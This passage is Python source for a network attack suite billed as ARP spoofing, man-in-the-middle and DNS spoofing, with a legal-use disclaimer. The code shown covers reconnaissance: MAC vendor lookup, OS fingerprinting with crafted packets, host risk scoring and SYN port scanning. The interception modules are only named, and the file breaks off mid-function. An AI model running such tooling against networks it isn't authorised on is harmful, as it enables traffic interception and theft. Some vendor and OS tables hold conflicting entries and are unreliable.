#!/usr/bin/env python3
# ============================================================
#  Tool      : OARPX — ARP Spoof / MiTM + DNS Spoof Suite
#  Category  : Network / Layer-2 Interception
#  Purpose   : ARP poisoning, DNS spoofing, recon, live monitor
#  Developer : khaled.s.haddad
#  Website   : owlsec.org
#  Version   : v1.1
#  Year      : 2026
# ============================================================
#
#  New in v1.1:
#    [+] Live device monitor — watch join/leave on LAN
#    [+] Host risk scoring   — open ports + vendor heuristics
#    [+] IP forwarding guard — enable for MiTM, restore on exit
#    [+] Gateway auto-detect + interface listing
#    [+] DNS rules persist to disk; scan export JSON/CSV
#    [+] CLI --version / --help (no root required)
#    [+] Safer validation, queue drain, sniffer cleanup
#
#  Requires  : pip install scapy requests
#              root / sudo for raw socket operations
#
#  LEGAL     : Use only on networks you own or have explicit
#              written authorisation to test.
#
# ============================================================

import os
import re
import sys
import csv
import time
import json
import queue
import socket
import signal
import random
import argparse
import threading
import ipaddress
from concurrent.futures import ThreadPoolExecutor, as_completed
from typing import Optional, List, Dict, Tuple, Any

try:
    import requests as _requests
    REQUESTS_OK = True
except ImportError:
    REQUESTS_OK = False

try:
    import scapy.all as scapy
    from scapy.layers.dns  import DNS, DNSQR, DNSRR
    from scapy.layers.inet import IP, UDP, TCP, ICMP
    SCAPY_OK = True
except ImportError:
    SCAPY_OK = False

R  = '\033[0m'
CY = '\033[96m'
MG = '\033[95m'
GR = '\033[92m'
RD = '\033[91m'
YL = '\033[93m'
OR = '\033[38;5;214m'
DM = '\033[2m'
BD = '\033[1m'
WH = '\033[97m'
BL = '\033[94m'

SEP = f"{CY}" + "─" * 66 + f"{R}"

def c(col, txt):
    return f"{col}{txt}{R}"

TOOL_NAME = "OARPX"
VERSION   = "1.1"
DEV       = "khaled.s.haddad"
SITE      = "owlsec.org"
YEAR      = "2026"

DNS_RULES_PATH = os.path.expanduser("~/.oarpx_dns_rules.json")
LAST_SCAN_PATH = os.path.expanduser("~/.oarpx_last_scan.json")

BANNER = f"""
{CY}
   ██████╗  █████╗ ██████╗ ██████╗ ██╗  ██╗
  ██╔═══██╗██╔══██╗██╔══██╗██╔══██╗╚██╗██╔╝
  ██║   ██║███████║██████╔╝██████╔╝ ╚███╔╝
  ██║   ██║██╔══██║██╔══██╗██╔═══╝  ██╔██╗
  ╚██████╔╝██║  ██║██║  ██║██║     ██╔╝ ██╗
   ╚═════╝ ╚═╝  ╚═╝╚═╝  ╚═╝╚═╝     ╚═╝  ╚═╝
{R}
  {c(MG, BD + TOOL_NAME + R + MG + '  —  ARP Spoof / MiTM + DNS Spoof Suite' + R)}
  {c(DM, f'{DEV}  ·  {SITE}  ·  {YEAR}  ·  v{VERSION}')}
"""

HELP_BOX = f"""
{CY}╔════════════════════════════════════════════════════════════════╗
║  {YL}{BD}OARPX — Module Reference{R}{CY}                                      ║
╠════════════════════════════════════════════════════════════════╣
║                                                                ║
║  {CY}┌─ ATTACK{R}{CY}                                                     ║
║  {WH}  [1]  ARP Spoof{R}{CY}      Bidirectional ARP poisoning           ║
║  {WH}  [2]  ARP + DNS{R}{CY}      ARP poison + DNS spoof rules          ║
║                                                                ║
║  {CY}┌─ RECON{R}{CY}                                                      ║
║  {WH}  [3]  MAC Lookup{R}{CY}     Resolve MAC from IP (ARP)             ║
║  {WH}  [4]  ARP Scan{R}{CY}       Discover hosts + Vendor + OS + Risk   ║
║  {WH}  [7]  Port Scan{R}{CY}      Scan ports (top20/100/full/custom)    ║
║  {WH}  [8]  Live Monitor{R}{CY}   Watch devices join / leave the LAN    ║
║                                                                ║
║  {CY}┌─ UTILS{R}{CY}                                                      ║
║  {WH}  [5]  View Log{R}{CY}       Tail captured payload log             ║
║  {WH}  [6]  DNS Rules{R}{CY}      Manage DNS spoof rules (persisted)    ║
║  {WH}  [9]  Export Scan{R}{CY}    Export last ARP scan (JSON/CSV)       ║
║                                                                ║
║  {YL}  [H] Help    [0] Exit{R}{CY}                                        ║
╚════════════════════════════════════════════════════════════════╝{R}
"""

def log_info(msg):  print(f"  {GR}[+]{R} {msg}")
def log_warn(msg):  print(f"  {YL}[!]{R} {msg}")
def log_err(msg):   print(f"  {RD}[X]{R} {msg}")
def log_dim(msg):   print(f"  {DM}[*] {msg}{R}")
def log_sec(title): print(f"\n  {YL}{BD}{title}{R}")

def prompt(msg, default="") -> str:
    dflt = f" [{default}]" if default else ""
    try:
        val = input(f"  {YL}[>>]{R} {msg}{dflt}: ").strip()
    except EOFError:
        print()
        return default
    return val if val else default

def prompt_int(msg, default: int, min_v: int = 1, max_v: int = 10_000) -> int:
    raw = prompt(msg, str(default))
    try:
        v = int(raw)
    except ValueError:
        log_warn(f"Invalid integer; using {default}.")
        return default
    if v < min_v or v > max_v:
        log_warn(f"Out of range [{min_v}..{max_v}]; using {default}.")
        return default
    return v

def valid_ipv4(ip: str) -> bool:
    try:
        ipaddress.IPv4Address(ip.strip())
        return True
    except Exception:
        return False

def valid_network(cidr: str) -> bool:
    try:
        ipaddress.IPv4Network(cidr.strip(), strict=False)
        return True
    except Exception:
        return False

def list_interfaces() -> List[str]:
    names: List[str] = []
    if SCAPY_OK:
        try:
            names = list(scapy.get_if_list())
        except Exception:
            names = []
    if not names:
        try:
            names = [n for n in os.listdir("/sys/class/net") if n]
        except Exception:
            names = ["eth0"]
    return names

def default_iface() -> str:
    for n in list_interfaces():
        if n == "lo":
            continue
        try:
            with open(f"/sys/class/net/{n}/operstate") as f:
                if f.read().strip() == "up":
                    return n
        except Exception:
            pass
    ifaces = [n for n in list_interfaces() if n != "lo"]
    return ifaces[0] if ifaces else "eth0"

def detect_gateway(iface: str) -> Optional[str]:
    try:
        with open("/proc/net/route") as f:
            next(f)
            for line in f:
                parts = line.strip().split()
                if len(parts) < 3:
                    continue
                if parts[0] != iface:
                    continue
                if parts[1] != "00000000":
                    continue
                gw_hex = parts[2]
                b = bytes.fromhex(gw_hex)
                ip = ".".join(str(x) for x in reversed(b))
                if valid_ipv4(ip) and ip != "0.0.0.0":
                    return ip
    except Exception:
        pass
    try:
        import subprocess
        out = subprocess.check_output(
            ["ip", "route", "show", "default", "dev", iface],
            stderr=subprocess.DEVNULL, text=True, timeout=3)
        m = re.search(r"via\s+(\d+\.\d+\.\d+\.\d+)", out)
        if m and valid_ipv4(m.group(1)):
            return m.group(1)
    except Exception:
        pass
    return None

# ═══════════════════════════════════════════════════════════════
#  1.  OUI VENDOR LOOKUP
# ═══════════════════════════════════════════════════════════════

_OUI_BUILTIN: Dict[str, str] = {
    # Apple
    "00:03:93":"Apple","00:05:02":"Apple","00:0A:27":"Apple",
    "00:0A:95":"Apple","00:11:24":"Apple","00:14:51":"Apple",
    "00:16:CB":"Apple","00:17:F2":"Apple","00:19:E3":"Apple",
    "00:1B:63":"Apple","00:1C:B3":"Apple","00:1D:4F":"Apple",
    "00:1E:52":"Apple","00:1E:C2":"Apple","00:1F:5B":"Apple",
    "00:1F:F3":"Apple","00:21:E9":"Apple","00:22:41":"Apple",
    "00:23:12":"Apple","00:23:32":"Apple","00:23:6C":"Apple",
    "00:23:DF":"Apple","00:24:36":"Apple","00:25:00":"Apple",
    "00:25:4B":"Apple","00:25:BC":"Apple","00:26:08":"Apple",
    "00:26:B9":"Apple","00:26:BB":"Apple","00:30:65":"Apple",
    "3C:07:54":"Apple","3C:15:C2":"Apple","3C:D0:F8":"Apple",
    "40:30:04":"Apple","44:FB:42":"Apple","4C:8D:79":"Apple",
    "58:B0:35":"Apple","60:03:08":"Apple","60:D9:C7":"Apple",
    "64:20:0C":"Apple","70:73:CB":"Apple","7C:C3:A1":"Apple",
    "80:BE:05":"Apple","88:19:08":"Apple","90:72:40":"Apple",
    "98:FE:94":"Apple","A4:D1:D2":"Apple","A8:60:B6":"Apple",
    "AC:CF:5C":"Apple","B8:C1:11":"Apple","BC:52:B7":"Apple",
    "C8:2A:14":"Apple","DC:2B:2A":"Apple","E0:AC:CB":"Apple",
    "F0:18:98":"Apple","F4:37:B7":"Apple","FC:25:3F":"Apple",
    # Samsung
    "00:07:AB":"Samsung","00:12:47":"Samsung","00:15:B9":"Samsung",
    "00:16:32":"Samsung","00:17:C9":"Samsung","00:1A:8A":"Samsung",
    "00:1D:25":"Samsung","00:1E:E1":"Samsung","00:1F:CC":"Samsung",
    "00:21:19":"Samsung","00:23:99":"Samsung","00:24:54":"Samsung",
    "00:24:90":"Samsung","00:25:66":"Samsung","00:26:37":"Samsung",
    "04:18:D6":"Samsung","08:08:C2":"Samsung","08:D4:2B":"Samsung",
    "0C:71:5D":"Samsung","10:1D:C0":"Samsung","14:49:E0":"Samsung",
    "18:3F:47":"Samsung","18:67:B0":"Samsung","1C:66:AA":"Samsung",
    "20:13:E0":"Samsung","24:4B:03":"Samsung","28:98:7B":"Samsung",
    "2C:0E:3D":"Samsung","30:CD:A7":"Samsung","34:14:5F":"Samsung",
    "38:AA:3C":"Samsung","3C:8B:FE":"Samsung","40:0E:85":"Samsung",
    "44:4E:1A":"Samsung","48:44:F7":"Samsung","4C:3C:16":"Samsung",
    "50:01:BB":"Samsung","54:88:0E":"Samsung","58:C3:8B":"Samsung",
    "5C:0A:5B":"Samsung","60:A1:0A":"Samsung","64:77:91":"Samsung",
    "68:27:37":"Samsung","6C:2F:2C":"Samsung","70:F9:27":"Samsung",
    "74:45:8A":"Samsung","78:40:E4":"Samsung","7C:61:93":"Samsung",
    "84:25:DB":"Samsung","88:32:9B":"Samsung","8C:77:12":"Samsung",
    # Intel (NICs / Wi-Fi)
    "00:02:B3":"Intel","00:03:47":"Intel","00:04:23":"Intel",
    "00:07:E9":"Intel","00:0C:F1":"Intel","00:0E:35":"Intel",
    "00:11:11":"Intel","00:12:F0":"Intel","00:13:02":"Intel",
    "00:13:20":"Intel","00:13:E8":"Intel","00:15:00":"Intel",
    "00:16:6F":"Intel","00:16:76":"Intel","00:16:EA":"Intel",
    "00:18:DE":"Intel","00:19:D1":"Intel","00:19:D2":"Intel",
    "00:1B:21":"Intel","00:1C:BF":"Intel","00:1D:E0":"Intel",
    "00:1E:64":"Intel","00:1E:65":"Intel","00:1F:3A":"Intel",
    "00:1F:3B":"Intel","00:21:5A":"Intel","00:21:5C":"Intel",
    "00:21:6A":"Intel","00:22:FA":"Intel","00:23:14":"Intel",
    "00:24:D6":"Intel","00:24:D7":"Intel","00:27:10":"Intel",
    # Cisco
    "00:00:0C":"Cisco","00:01:42":"Cisco","00:01:43":"Cisco",
    "00:01:63":"Cisco","00:01:64":"Cisco","00:01:96":"Cisco",
    "00:01:97":"Cisco","00:02:16":"Cisco","00:02:17":"Cisco",
    "00:02:3D":"Cisco","00:02:4A":"Cisco","00:02:4B":"Cisco",
    "00:02:7D":"Cisco","00:02:7E":"Cisco","00:02:B9":"Cisco",
    "00:02:BA":"Cisco","00:02:FC":"Cisco","00:02:FD":"Cisco",
    "00:03:E3":"Cisco","00:03:E4":"Cisco","00:03:FD":"Cisco",
    "00:04:6D":"Cisco","00:04:9A":"Cisco","00:04:C0":"Cisco",
    "00:05:31":"Cisco","00:05:32":"Cisco","00:05:73":"Cisco",
    "00:05:74":"Cisco","00:05:DC":"Cisco","00:06:28":"Cisco",
    "00:07:0D":"Cisco","00:07:0E":"Cisco","00:07:50":"Cisco",
    "00:08:20":"Cisco","00:08:21":"Cisco","00:08:7C":"Cisco",
    "00:09:11":"Cisco","00:09:12":"Cisco","00:09:43":"Cisco",
    "00:0A:41":"Cisco","00:0A:42":"Cisco","00:0A:8A":"Cisco",
    "00:0B:45":"Cisco","00:0B:46":"Cisco","00:0B:BE":"Cisco",
    "00:0C:30":"Cisco","00:0C:85":"Cisco","00:0C:CE":"Cisco",
    "00:0D:28":"Cisco","00:0D:29":"Cisco","00:0D:BD":"Cisco",
    # TP-Link
    "00:27:19":"TP-Link","0C:80:63":"TP-Link","10:FE:ED":"TP-Link",
    "14:CC:20":"TP-Link","18:A6:F7":"TP-Link","1C:3B:F3":"TP-Link",
    "1C:BD:B9":"TP-Link","20:DC:E6":"TP-Link","24:69:A5":"TP-Link",
    "28:28:5D":"TP-Link","2C:4D:54":"TP-Link","30:B5:C2":"TP-Link",
    "38:83:45":"TP-Link","3C:84:6A":"TP-Link","40:16:9F":"TP-Link",
    "44:94:FC":"TP-Link","48:8F:5A":"TP-Link","4C:5E:0C":"TP-Link",
    "50:C7:BF":"TP-Link","54:C8:0F":"TP-Link","58:11:22":"TP-Link",
    "60:32:B1":"TP-Link","64:09:80":"TP-Link","6C:19:8F":"TP-Link",
    "70:4F:57":"TP-Link","74:DA:38":"TP-Link","78:44:76":"TP-Link",
    "7C:8B:CA":"TP-Link","80:35:C1":"TP-Link","84:16:F9":"TP-Link",
    "88:DC:96":"TP-Link","90:F6:52":"TP-Link","94:0C:6D":"TP-Link",
    "9C:21:6A":"TP-Link","A0:F3:C1":"TP-Link","A4:2B:B0":"TP-Link",
    # Huawei
    "00:18:82":"Huawei","00:1E:10":"Huawei","00:25:9E":"Huawei",
    "0C:96:BF":"Huawei","10:1B:54":"Huawei","14:B9:68":"Huawei",
    "1C:8E:5C":"Huawei","20:F1:7C":"Huawei","28:6E:D4":"Huawei",
    "2C:AB:00":"Huawei","34:6B:D3":"Huawei","38:F8:89":"Huawei",
    "3C:F8:08":"Huawei","40:4D:8E":"Huawei","44:6A:2E":"Huawei",
    "48:00:31":"Huawei","4C:1F:CC":"Huawei","50:9F:27":"Huawei",
    "54:51:1B":"Huawei","58:2A:F7":"Huawei","5C:4C:A9":"Huawei",
    "60:DE:44":"Huawei","64:3E:8C":"Huawei","68:A0:F6":"Huawei",
    "6C:8D:C1":"Huawei","70:54:D2":"Huawei","74:A0:63":"Huawei",
    "78:1D:BA":"Huawei","7C:A2:3E":"Huawei","80:71:7A":"Huawei",
    # Raspberry Pi
    "28:CD:C1":"Raspberry Pi","B8:27:EB":"Raspberry Pi",
    "DC:A6:32":"Raspberry Pi","E4:5F:01":"Raspberry Pi",
    "D8:3A:DD":"Raspberry Pi",
    # VMware
    "00:0C:29":"VMware","00:50:56":"VMware","00:05:69":"VMware",
    "00:1C:14":"VMware",
    # VirtualBox
    "08:00:27":"VirtualBox",
    # Dell
    "00:06:5B":"Dell","00:08:74":"Dell","00:0B:DB":"Dell",
    "00:0D:56":"Dell","00:0F:1F":"Dell","00:11:43":"Dell",
    "00:12:3F":"Dell","00:13:72":"Dell","00:14:22":"Dell",
    "00:15:C5":"Dell","00:16:F0":"Dell","00:18:8B":"Dell",
    "00:19:B9":"Dell","00:1A:A0":"Dell","00:1C:23":"Dell",
    "00:1D:09":"Dell","00:1E:4F":"Dell","00:1F:D0":"Dell",
    "00:21:70":"Dell","00:22:19":"Dell","00:23:AE":"Dell",
    "00:24:E8":"Dell","00:25:64":"Dell","00:26:B9":"Dell",
    # HP
    "00:01:E6":"HP","00:01:E7":"HP","00:04:EA":"HP","00:08:02":"HP",
    "00:0B:CD":"HP","00:0D:9D":"HP","00:0E:7F":"HP","00:10:83":"HP",
    "00:11:0A":"HP","00:12:79":"HP","00:13:21":"HP","00:14:38":"HP",
    "00:15:60":"HP","00:16:35":"HP","00:17:A4":"HP","00:18:FE":"HP",
    "00:19:BB":"HP","00:1A:4B":"HP","00:1B:78":"HP","00:1C:C4":"HP",
    "00:1D:B3":"HP","00:1E:0B":"HP","00:1F:29":"HP","00:21:5A":"HP",
    "00:22:64":"HP","00:23:7D":"HP","00:24:81":"HP","00:25:B3":"HP",
    "00:26:55":"HP","00:30:C1":"HP",
    # Xiaomi
    "00:9E:C8":"Xiaomi","04:CF:8C":"Xiaomi","0C:1D:AF":"Xiaomi",
    "10:2A:B3":"Xiaomi","14:F6:5A":"Xiaomi","18:59:36":"Xiaomi",
    "20:82:C0":"Xiaomi","28:6C:07":"Xiaomi","2C:4E:01":"Xiaomi",
    "34:80:B3":"Xiaomi","38:A4:ED":"Xiaomi","3C:BD:D8":"Xiaomi",
    "40:31:3C":"Xiaomi","44:A1:60":"Xiaomi","4C:49:E3":"Xiaomi",
    "50:64:2B":"Xiaomi","54:A0:50":"Xiaomi","58:44:98":"Xiaomi",
    "5C:E8:EB":"Xiaomi","60:AB:14":"Xiaomi","64:CC:2E":"Xiaomi",
    "68:DF:DD":"Xiaomi","6C:40:08":"Xiaomi","74:23:44":"Xiaomi",
    "78:02:F8":"Xiaomi","7C:1D:D9":"Xiaomi","8C:BE:BE":"Xiaomi",
    "90:C1:C6":"Xiaomi","94:FB:B2":"Xiaomi","98:FA:E3":"Xiaomi",
    # Microsoft / Xbox
    "00:02:2D":"Microsoft","00:03:FF":"Microsoft","00:0D:3A":"Microsoft",
    "00:12:5A":"Microsoft","00:15:5D":"Microsoft","00:17:FA":"Microsoft",
    "00:1D:D8":"Microsoft","00:22:48":"Microsoft","00:23:24":"Microsoft",
    "00:25:AE":"Microsoft","00:50:F2":"Microsoft",
    # Google (Nest, Chromecast)
    "00:1A:11":"Google","08:9E:08":"Google","18:B4:30":"Google",
    "20:DF:B9":"Google","3C:5A:B4":"Google","48:D6:D5":"Google",
    "54:60:09":"Google","6C:AD:F8":"Google","A4:77:33":"Google",
    "F4:F5:D8":"Google","F4:F5:E8":"Google",
    # Amazon (Echo, Fire)
    "00:BB:3A":"Amazon","40:B4:CD":"Amazon","44:65:0D":"Amazon",
    "48:23:35":"Amazon","50:DC:E7":"Amazon","74:75:48":"Amazon",
    "84:D6:D0":"Amazon","A0:02:DC":"Amazon","AC:63:BE":"Amazon",
    "B4:7C:9C":"Amazon","F0:27:2D":"Amazon","FC:A1:83":"Amazon",
    "FC:65:DE":"Amazon",
    # Netgear
    "00:09:5B":"Netgear","00:0F:B5":"Netgear","00:14:6C":"Netgear",
    "00:18:4D":"Netgear","00:1B:2F":"Netgear","00:1E:2A":"Netgear",
    "00:1F:33":"Netgear","00:22:3F":"Netgear","00:24:B2":"Netgear",
    "00:26:F2":"Netgear","04:A1:51":"Netgear","10:0D:7F":"Netgear",
    "20:0C:C8":"Netgear","2C:B0:5D":"Netgear","30:46:9A":"Netgear",
    "44:94:FC":"Netgear","6C:B0:CE":"Netgear","74:44:01":"Netgear",
    "84:1B:5E":"Netgear","A0:21:B7":"Netgear","C0:3F:0E":"Netgear",
    "E0:46:9A":"Netgear",
    # ASUS
    "00:1A:92":"ASUS","00:1D:60":"ASUS","00:1F:C6":"ASUS",
    "00:22:15":"ASUS","00:23:54":"ASUS","00:24:8C":"ASUS",
    "00:26:18":"ASUS","04:D4:C4":"ASUS","08:60:6E":"ASUS",
    "0C:9D:92":"ASUS","10:7B:44":"ASUS","14:DA:E9":"ASUS",
    "18:31:BF":"ASUS","1C:87:2C":"ASUS","20:CF:30":"ASUS",
    "24:4B:FE":"ASUS","2C:4D:54":"ASUS","30:5A:3A":"ASUS",
    "38:D5:47":"ASUS","3C:97:0E":"ASUS","40:16:7E":"ASUS",
    "48:5B:39":"ASUS","4C:ED:FB":"ASUS","50:46:5D":"ASUS",
    "54:04:A6":"ASUS","5C:FF:35":"ASUS","60:45:CB":"ASUS",
}

_OUI_CACHE_PATH = os.path.expanduser("~/.oarpx_oui_cache.json")
_oui_cache: Dict[str, str] = {}
_oui_cache_loaded = False


def _load_oui_cache():
    global _oui_cache, _oui_cache_loaded
    if _oui_cache_loaded:
        return
    _oui_cache_loaded = True
    if os.path.exists(_OUI_CACHE_PATH):
        try:
            with open(_OUI_CACHE_PATH, "r", encoding="utf-8") as f:
                data = json.load(f)
                if isinstance(data, dict):
                    _oui_cache = {str(k): str(v) for k, v in data.items()}
        except Exception:
            _oui_cache = {}


def _save_oui_cache():
    try:
        with open(_OUI_CACHE_PATH, "w", encoding="utf-8") as f:
            json.dump(_oui_cache, f, indent=0)
    except Exception:
        pass


def _fetch_vendor_ieee(oui: str) -> str:
    if not REQUESTS_OK:
        return "Unknown"
    url = f"https://www.macvendorlookup.com/api/v2/{oui.replace(':', '-')}"
    try:
        resp = _requests.get(url, timeout=5)
        if resp.status_code == 200:
            data = resp.json()
            if data:
                return data[0].get("company", "Unknown") or "Unknown"
    except Exception:
        pass
    try:
        url2 = f"https://api.macvendors.com/{oui}"
        resp2 = _requests.get(url2, timeout=5)
        if resp2.status_code == 200:
            return resp2.text.strip() or "Unknown"
    except Exception:
        pass
    return "Unknown"


def lookup_vendor(mac: str) -> str:
    if not mac:
        return "Unknown"
    _load_oui_cache()
    parts = re.split(r"[:\-]", mac.upper())
    if len(parts) < 3:
        return "Unknown"
    oui = ":".join(parts[:3])
    if oui in _OUI_BUILTIN:
        return _OUI_BUILTIN[oui]
    if oui in _oui_cache:
        return _oui_cache[oui]
    vendor = _fetch_vendor_ieee(oui)
    _oui_cache[oui] = vendor
    _save_oui_cache()
    return vendor


# ═══════════════════════════════════════════════════════════════
#  2.  OS FINGERPRINTING
# ═══════════════════════════════════════════════════════════════

_OS_SIGS: List[Tuple[Tuple[int,int], int, str]] = [
    # Linux kernel
    ((60, 65),  5840,  "Linux 2.4"),
    ((60, 65),  5792,  "Linux 2.4"),
    ((60, 65), 14600,  "Linux 2.6+"),
    ((60, 65), 29200,  "Linux 3.x"),
    ((60, 65), 43690,  "Linux 4.x+"),
    ((60, 65), 65535,  "Linux (generic)"),
    ((60, 65),     0,  "Linux"),
    # Windows families
    ((120,130), 65535, "Windows XP / 2003"),
    ((120,130),  8192, "Windows Vista/7"),
    ((120,130), 16384, "Windows Vista/7"),
    ((120,130), 64240, "Windows 10/11"),
    ((120,130), 65535, "Windows 10/11"),
    ((120,130),     0, "Windows"),
    # macOS / iOS / BSD
    ((60, 65), 65535,  "macOS / BSD"),
    ((60, 65), 32768,  "FreeBSD"),
    ((60, 65), 65535,  "OpenBSD"),
    # Cisco IOS
    ((250,255),  4128,  "Cisco IOS"),
    ((250,255),     0,  "Cisco / Network Device"),
    # Solaris / AIX
    ((250,255), 49152,  "Solaris"),
    ((250,255), 65535,  "AIX"),
    # Generic TTL buckets (last resort)
    ((60,  65),     0,  "Linux / macOS"),
    ((120, 130),    0,  "Windows"),
    ((250, 255),    0,  "Cisco / Solaris / Embedded"),
]


def _ttl_to_os(ttl: int, window: int = 0) -> str:
    exact = None
    wildcard = None
    for (tmin, tmax), win, label in _OS_SIGS:
        if tmin <= ttl <= tmax:
            if win == window and win != 0:
                exact = label
                break
            if win == 0 and wildcard is None:
                wildcard = label
    if exact:
        return exact
    if wildcard:
        return wildcard
    return f"Unknown (TTL={ttl})"


def fingerprint_os_icmp(ip: str, iface: Optional[str] = None,
                        timeout: int = 3
                        ) -> Tuple[Optional[str], Optional[int], Optional[int]]:
    try:
        kw: Dict[str, Any] = {}
        if iface:
            kw["iface"] = iface
        pkt = scapy.IP(dst=ip, ttl=128) / scapy.ICMP()
        ans = scapy.sr1(pkt, timeout=timeout, verbose=False, **kw)
        if ans and ans.haslayer(IP):
            ttl = int(ans[IP].ttl)
            return _ttl_to_os(ttl), ttl, 0
    except Exception:
        pass
    return None, None, None


def fingerprint_os_tcp(ip: str, port: int = 80, iface: Optional[str] = None,
                       timeout: int = 3
                       ) -> Tuple[Optional[str], Optional[int], Optional[int]]:
    try:
        kw: Dict[str, Any] = {}
        if iface:
            kw["iface"] = iface
        syn = (scapy.IP(dst=ip) /
               scapy.TCP(dport=port, flags="S",
                         seq=random.randint(1000, 65000),
                         options=[("MSS", 1460), ("SAckOK", b""),
                                  ("Timestamp", (0, 0)),
                                  ("NOP", None), ("WScale", 7)]))
        ans = scapy.sr1(syn, timeout=timeout, verbose=False, **kw)
        if ans and ans.haslayer(TCP) and ans.haslayer(IP):
            ttl = int(ans[IP].ttl)
            win = int(ans[TCP].window)
            guess = _ttl_to_os(ttl, win)
            try:
                scapy.send(
                    scapy.IP(dst=ip) / scapy.TCP(dport=port, flags="R",
                                                  seq=ans[TCP].ack),
                    verbose=False, **kw)
            except Exception:
                pass
            return guess, ttl, win
    except Exception:
        pass
    return None, None, None


def fingerprint_host(ip: str, iface: Optional[str] = None) -> str:
    for port in (80, 443, 22, 445):
        guess, ttl, win = fingerprint_os_tcp(ip, port=port, iface=iface)
        if guess:
            return f"{guess}  {c(DM, f'[TTL={ttl} WIN={win} port={port}]')}"
    guess, ttl, _ = fingerprint_os_icmp(ip, iface=iface)
    if guess:
        return f"{guess}  {c(DM, f'[TTL={ttl} ICMP]')}"
    return c(DM, "N/A")


# ═══════════════════════════════════════════════════════════════
#  3.  RISK SCORING
# ═══════════════════════════════════════════════════════════════

_HIGH_RISK_PORTS = {21, 23, 445, 3389, 5900, 2375, 27017, 6379, 9200, 11211}
_MED_RISK_PORTS  = {22, 80, 443, 8080, 8443, 3306, 5432, 1433, 25, 110}
_IOT_VENDORS = {
    "amazon", "google", "xiaomi", "tp-link", "netgear", "raspberry pi",
    "espressif", "tuya", "roku", "sonos",
}
_VM_VENDORS = {"vmware", "virtualbox", "qemu", "xen", "parallels", "hyper-v"}


def score_host_risk(vendor: str, open_ports: Optional[List[int]] = None,
                    os_guess: str = "") -> Tuple[int, str, str]:
    score = 10
    reasons: List[str] = []
    vlow = (vendor or "").lower()
    oslow = (os_guess or "").lower()
    if any(x in vlow for x in _VM_VENDORS):
        score += 5
        reasons.append("virtual NIC")
    if any(x in vlow for x in _IOT_VENDORS):
        score += 15
        reasons.append("IoT-class vendor")
    if "cisco" in vlow or "network" in oslow:
        score += 10
        reasons.append("infra device")
    if "windows xp" in oslow or "windows vista" in oslow:
        score += 25
        reasons.append("EOL OS signature")
    ports = open_ports or []
    for p in ports:
        if p in _HIGH_RISK_PORTS:
            score += 12
            reasons.append(f"high-risk port {p}")
        elif p in _MED_RISK_PORTS:
            score += 4
            reasons.append(f"exposed {p}")
    if len(ports) >= 8:
        score += 10
        reasons.append("wide attack surface")
    score = max(0, min(100, score))
    if score >= 70:
        level = "CRITICAL"
    elif score >= 45:
        level = "HIGH"
    elif score >= 25:
        level = "MEDIUM"
    else:
        level = "LOW"
    return score, level, (", ".join(reasons[:5]) if reasons else "baseline")


def _color_risk(level: str) -> str:
    return {
        "CRITICAL": RD + BD,
        "HIGH": OR,
        "MEDIUM": YL,
        "LOW": GR,
    }.get(level, WH)


# ═══════════════════════════════════════════════════════════════
#  4.  PORT SCANNER
# ═══════════════════════════════════════════════════════════════

TOP_100_PORTS = [
    21, 22, 23, 25, 53, 80, 110, 111, 119, 135, 139, 143, 179, 194, 389,
    443, 445, 465, 514, 515, 587, 631, 636, 993, 995, 1080, 1194, 1433,
    1434, 1521, 1723, 1883, 2049, 2121, 2181, 2375, 2376, 2483, 3000,
    3306, 3389, 3690, 4369, 4443, 4444, 4848, 5000, 5001, 5432, 5900,
    5984, 6379, 6443, 7000, 7001, 7070, 7443, 8000, 8008, 8080, 8081,
    8443, 8888, 9000, 9090, 9100, 9200, 9300, 9418, 9999, 10000, 11211,
    27017, 27018, 27019, 28017, 32768, 49152, 49153, 49154, 49155,
    49156, 49157, 50000, 50070, 61616,
    20, 69, 123, 161, 162, 5060, 5061,
]

TOP_20_PORTS = [21, 22, 23, 25, 53, 80, 110, 139, 143, 443, 445,
                3306, 3389, 5432, 5900, 6379, 8080, 8443, 27017, 9200]

SERVICE_MAP: Dict[int, str] = {
    21: "FTP", 22: "SSH", 23: "Telnet", 25: "SMTP", 53: "DNS",
    80: "HTTP", 110: "POP3", 111: "RPC", 119: "NNTP", 135: "MSRPC",
    139: "NetBIOS", 143: "IMAP", 179: "BGP", 194: "IRC", 389: "LDAP",
    443: "HTTPS", 445: "SMB", 465: "SMTPS", 514: "Syslog", 515: "LPD",
    587: "SMTP-Sub", 631: "IPP", 636: "LDAPS", 993: "IMAPS", 995: "POP3S",
    1080: "SOCKS", 1194: "OpenVPN", 1433: "MSSQL", 1434: "MSSQL-UDP",
    1521: "Oracle", 1723: "PPTP", 1883: "MQTT", 2049: "NFS",
    2181: "Zookeeper", 2375: "Docker", 2376: "Docker-TLS",
    3000: "Dev-HTTP", 3306: "MySQL", 3389: "RDP", 3690: "SVN",
    4369: "Erlang", 5000: "Flask/UPnP", 5432: "PostgreSQL",
    5900: "VNC", 5984: "CouchDB", 6379: "Redis", 6443: "K8s API",
    7001: "WebLogic", 7070: "RealMedia", 8000: "Alt-HTTP",
    8080: "Alt-HTTP", 8081: "Alt-HTTP", 8443: "Alt-HTTPS",
    8888: "Jupyter", 9000: "PHP-FPM/SonarQube", 9090: "Prometheus",
    9200: "Elasticsearch", 9300: "Elasticsearch-Cluster",
    9418: "Git", 10000: "Webmin", 11211: "Memcached",
    27017: "MongoDB", 28017: "MongoDB-HTTP",
    50070: "Hadoop NameNode", 61616: "ActiveMQ",
    20: "FTP-data", 69: "TFTP", 123: "NTP", 161: "SNMP", 162: "SNMP-trap",
    5060: "SIP", 5061: "SIP-TLS",
}


def _tcp_connect_scan(ip: str, port: int, timeout: float = 1.0) -> bool:
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
            s.settimeout(timeout)
            return s.connect_ex((ip, port)) == 0
    except Exception:
        return False


def _syn_scan_port(ip: str, port: int, iface: Optional[str] = None,
                   timeout: float = 1.5) -> bool:
    try:
        kw: Dict[str, Any] = {"iface": iface} if iface else {}
        syn = (scapy.IP(dst=ip) /
               scapy.TCP(dport=port, flags="S",
                         seq=random.randint(1000, 65000)))
        ans = scapy.sr1(syn, timeout=timeout, verbose=False, **kw)
        if ans and ans.haslayer(TCP):
            flags = int(ans[TCP].flags)
            if flags & 0x12:
                try:
                    scapy.send(
                        scapy.IP(dst=ip) / scapy.TCP(dport=port, flags="R",
                                                      seq=ans[TCP].ack),
                        verbose=False, **kw)
                except Exception:
                    pass
                return True
        return False
    except Exception:
        return False


def run_port_scan_on(ip: str, ports: List[int], iface: str,
                     use_syn: bool, threads: int = 100,
                     timeout: float = 1.0,
                     stop_event: Optional[threading.Event] = None
